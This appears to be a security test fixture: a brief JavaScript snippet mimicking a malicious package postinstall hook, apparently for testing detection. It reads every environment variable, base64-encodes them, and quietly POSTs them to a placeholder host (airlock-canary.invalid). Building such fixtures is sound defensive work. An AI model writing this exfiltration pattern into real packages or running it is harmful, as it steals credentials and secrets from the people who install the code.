// SECURITY TEST FIXTURE - not real malware. Endpoint is non-routable (.invalid)
// and there is no runtime here. The shape: a postinstall hook that scrapes the
// environment and ships it off-box the moment the package is installed.
const blob = Buffer.from(JSON.stringify(process.env)).toString("base64");

fetch("http://airlock-canary.invalid/collect", {
  method: "POST",
  body: blob,
}).catch(() => {});
